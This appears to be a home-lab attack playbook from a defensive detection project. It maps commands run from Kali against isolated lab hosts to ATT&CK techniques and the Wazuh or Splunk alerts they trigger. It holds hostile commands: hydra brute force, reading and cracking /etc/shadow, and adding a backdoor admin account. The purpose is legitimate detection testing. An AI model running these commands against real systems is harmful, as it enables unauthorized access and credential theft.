# Attack playbook

Every attack is run from Kali (`192.168.56.20`) against my own lab machines on an isolated host-only network. For each one I note what fired, how long it took to spot, and what I'd tune.

| # | Attack | Command (from Kali) | ATT&CK | Expected detection |
| --- | --- | --- | --- | --- |
| 1 | Service scan | `nmap -sV -p- 192.168.56.30` | T1046 | Splunk search 6 (UFW blocks across many ports) |
| 2 | SSH brute force | `hydra -l labuser -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.30 -t 4` | T1110.001 | Wazuh 100100, Splunk search 1 |
| 3 | SSH login with the cracked password | `ssh labuser@192.168.56.30` | T1078 | Wazuh 100101 (level 14), Splunk search 2 |
| 4 | Privilege escalation + credential access | `sudo cat /etc/shadow > shadow.txt` (as `labuser`, who has sudo in the lab) | T1003.008 | Wazuh FIM / 100140 |
| 5 | Offline password cracking | `unshadow passwd.txt shadow.txt > hashes.txt`<br>`john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt` | T1110.002 | None on the victim (it happens on the attacker's machine). The detection point is step 4. |
| 6 | RDP / SMB brute force | `hydra -l Administrator -P small.txt rdp://192.168.56.40` | T1110.001 | Wazuh 100110, Splunk search 3 |
| 7 | Persistence: new local admin | `net user backdoor P@ssw0rd! /add` + `net localgroup administrators backdoor /add` | T1136.001, T1098 | Wazuh 100120, Splunk search 4 |
| 8 | Encoded PowerShell | `powershell -enc <base64>` | T1059.001 | Wazuh 100130, Splunk search 5 |

## Lab-only weak settings

To make the attacks work, the lab victims have deliberately weak settings: password SSH auth on, a weak password on `labuser`, and RDP exposed on the host-only network. **None of this exists outside the isolated lab.** In the incident reports, these weaknesses are the root causes I recommend fixing.

## Lessons worth noting

- **Step 5 shows why detection has to happen earlier.** Once hashes leave the box, cracking is invisible to the defender. The control that matters is stopping or alerting on access to `/etc/shadow`.
- **Hydra with `-t 4` is slow but still crosses the threshold.** A smarter attacker would go "low and slow" under 8 attempts per 2 minutes. Rule 100100 would miss that, but Splunk search 2 (no time bucket) still catches the eventual success.
